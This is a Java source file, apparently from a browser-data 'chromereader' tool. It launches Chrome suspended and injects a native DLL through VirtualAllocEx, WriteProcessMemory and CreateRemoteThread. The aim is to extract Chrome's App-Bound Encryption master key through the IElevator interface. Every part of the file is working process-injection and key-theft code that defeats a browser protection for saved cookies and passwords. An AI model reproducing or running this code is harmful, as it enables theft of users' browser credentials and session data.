package com.chromereader.abe;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.concurrent.TimeUnit;

import com.sun.jna.Memory;
import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.BaseTSD.SIZE_T;
import com.sun.jna.platform.win32.Kernel32;
import com.sun.jna.platform.win32.WinBase;
import com.sun.jna.platform.win32.WinDef.DWORD;
import com.sun.jna.platform.win32.WinDef.HMODULE;
import com.sun.jna.platform.win32.WinNT.HANDLE;
import com.sun.jna.ptr.IntByReference;

/**
 * IElevator key extraction via LoadLibrary into suspended chrome.exe
 * (xaitax Chrome-App-Bound-Encryption-Decryption approach).
 */
public final class ChromeAbeInjector {

    private static final int CREATE_SUSPENDED = 0x00000004;
    private static final int CREATE_UNICODE_ENVIRONMENT = 0x00000400;
    private static final int MEM_COMMIT = 0x1000;
    private static final int MEM_RESERVE = 0x2000;
    private static final int PAGE_READWRITE = 0x04;

    public record AbeKey(byte[] key32, String message) {}

    private ChromeAbeInjector() {}

    public static AbeKey extractKey(Path chromeExe, Path localState) throws IOException {
        return extractKey(chromeExe, localState, "chrome");
    }

    public static AbeKey extractKey(Path browserExe, Path localState, String browserId) throws IOException {
        Path dll = resolveNativeDll();
        if (!Files.isRegularFile(dll)) {
            throw new IOException("chrome_abe.dll not found: " + dll + " — run build.ps1");
        }
        String id = browserId == null || browserId.isBlank() ? "chrome" : browserId;
        Path resultFile = Files.createTempFile("chrome-abe-", ".txt");
        WinBase.PROCESS_INFORMATION pi = null;
        try {
            pi = createSuspendedChrome(browserExe, Map.of(
                    "JB_CHROME_ABE_RESULT", resultFile.toAbsolutePath().toString(),
                    "JB_CHROME_ABE_LOCALSTATE", localState.toAbsolutePath().toString(),
                    "JB_ABE_BROWSER", id));
            injectDll(pi.hProcess, dll);
            String line = waitForResult(resultFile, 45);
            if (line == null) {
                return new AbeKey(null, "timeout waiting for IElevator");
            }
            if (line.startsWith("ERR:")) {
                return new AbeKey(null, line.substring(4));
            }
            if (!line.startsWith("OK:")) {
                return new AbeKey(null, line);
            }
            byte[] key = hexToBytes(line.substring(3));
            if (key == null || key.length != 32) {
                return new AbeKey(null, "bad key length");
            }
            return new AbeKey(key, "ok");
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            return new AbeKey(null, e.getMessage());
        } finally {
            if (pi != null) {
                Kernel32Extra.INSTANCE.TerminateProcess(pi.hProcess, 1);
                Kernel32.INSTANCE.CloseHandle(pi.hThread);
                Kernel32.INSTANCE.CloseHandle(pi.hProcess);
            }
            Files.deleteIfExists(resultFile);
        }
    }

    private static Path resolveNativeDll() {
        Path rel = Paths.get("native", "windows-x64", "chrome_abe.dll");
        if (Files.isRegularFile(rel)) {
            return rel.toAbsolutePath();
        }
        return rel.toAbsolutePath();
    }

    private static WinBase.PROCESS_INFORMATION createSuspendedChrome(
            Path chromeExe, Map<String, String> extraEnv) throws IOException {
        String cmd = "\"" + chromeExe.toAbsolutePath() + "\""
                + " --headless=new --disable-gpu --no-first-run --disable-sync about:blank";
        WinBase.STARTUPINFO si = new WinBase.STARTUPINFO();
        si.cb = new DWORD(si.size());
        WinBase.PROCESS_INFORMATION pi = new WinBase.PROCESS_INFORMATION();
        char[] envBlock = buildUnicodeEnvBlock(extraEnv);
        Memory envMem = new Memory((long) envBlock.length * 2L + 2L);
        for (int i = 0; i < envBlock.length; i++) {
            envMem.setShort((long) i * 2L, (short) envBlock[i]);
        }
        envMem.setShort((long) envBlock.length * 2L, (short) 0);
        boolean ok = Kernel32.INSTANCE.CreateProcess(
                null, cmd, null, null, false,
                new DWORD(CREATE_SUSPENDED | CREATE_UNICODE_ENVIRONMENT),
                envMem, null, si, pi);
        if (!ok) {
            throw new IOException("CreateProcess failed: " + Kernel32.INSTANCE.GetLastError());
        }
        return pi;
    }

    private static char[] buildUnicodeEnvBlock(Map<String, String> extra) {
        List<String> pairs = new ArrayList<>();
        for (Map.Entry<String, String> e : System.getenv().entrySet()) {
            pairs.add(e.getKey() + "=" + e.getValue());
        }
        for (Map.Entry<String, String> e : extra.entrySet()) {
            pairs.removeIf(s -> s.startsWith(e.getKey() + "="));
            pairs.add(e.getKey() + "=" + e.getValue());
        }
        int chars = 1;
        for (String p : pairs) {
            chars += p.length() + 1;
        }
        char[] block = new char[chars];
        int i = 0;
        for (String p : pairs) {
            for (int c = 0; c < p.length(); c++) {
                block[i++] = p.charAt(c);
            }
            block[i++] = 0;
        }
        block[i] = 0;
        return block;
    }

    private static void injectDll(HANDLE process, Path dllPath) throws IOException {
        byte[] pathBytes = (dllPath.toAbsolutePath().toString() + "\0").getBytes(StandardCharsets.US_ASCII);
        Pointer remote = Kernel32.INSTANCE.VirtualAllocEx(
                process, null, new SIZE_T(pathBytes.length),
                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (remote == null) {
            throw new IOException("VirtualAllocEx: " + Kernel32.INSTANCE.GetLastError());
        }
        Memory local = new Memory(pathBytes.length);
        local.write(0, pathBytes, 0, pathBytes.length);
        IntByReference written = new IntByReference();
        if (!Kernel32.INSTANCE.WriteProcessMemory(process, remote, local, pathBytes.length, written)) {
            throw new IOException("WriteProcessMemory: " + Kernel32.INSTANCE.GetLastError());
        }
        HMODULE k32 = Kernel32Extra.INSTANCE.LoadLibrary("kernel32.dll");
        Pointer loadLib = Kernel32Extra.INSTANCE.GetProcAddress(k32, "LoadLibraryA");
        HANDLE thread = Kernel32Extra.INSTANCE.CreateRemoteThread(
                process, null, 0, loadLib, remote, 0, new IntByReference());
        if (thread == null) {
            throw new IOException("CreateRemoteThread: " + Kernel32.INSTANCE.GetLastError());
        }
        Kernel32.INSTANCE.WaitForSingleObject(thread, 30_000);
        Kernel32.INSTANCE.CloseHandle(thread);
    }

    private static String waitForResult(Path file, int timeoutSec) throws InterruptedException {
        long deadline = System.nanoTime() + TimeUnit.SECONDS.toNanos(timeoutSec);
        while (System.nanoTime() < deadline) {
            if (Files.isRegularFile(file)) {
                try {
                    String s = Files.readString(file, StandardCharsets.UTF_8).trim();
                    if (!s.isBlank()) {
                        return s.lines().findFirst().orElse("");
                    }
                } catch (IOException ignored) {
                    /* retry */
                }
            }
            Thread.sleep(300);
        }
        return null;
    }

    private static byte[] hexToBytes(String hex) {
        if (hex == null || (hex.length() & 1) != 0) {
            return null;
        }
        byte[] out = new byte[hex.length() / 2];
        for (int i = 0; i < out.length; i++) {
            int hi = Character.digit(hex.charAt(i * 2), 16);
            int lo = Character.digit(hex.charAt(i * 2 + 1), 16);
            if (hi < 0 || lo < 0) {
                return null;
            }
            out[i] = (byte) ((hi << 4) | lo);
        }
        return out;
    }

    interface Kernel32Extra extends com.sun.jna.win32.StdCallLibrary {
        Kernel32Extra INSTANCE = com.sun.jna.Native.load("kernel32", Kernel32Extra.class,
                com.sun.jna.win32.W32APIOptions.ASCII_OPTIONS);

        HMODULE LoadLibrary(String name);

        Pointer GetProcAddress(HMODULE hModule, String name);

        HANDLE CreateRemoteThread(HANDLE hProcess, WinBase.SECURITY_ATTRIBUTES lpThreadAttributes,
                int dwStackSize, Pointer lpStartAddress, Pointer lpParameter,
                int dwCreationFlags, IntByReference lpThreadId);

        boolean TerminateProcess(HANDLE hProcess, int code);
    }
}
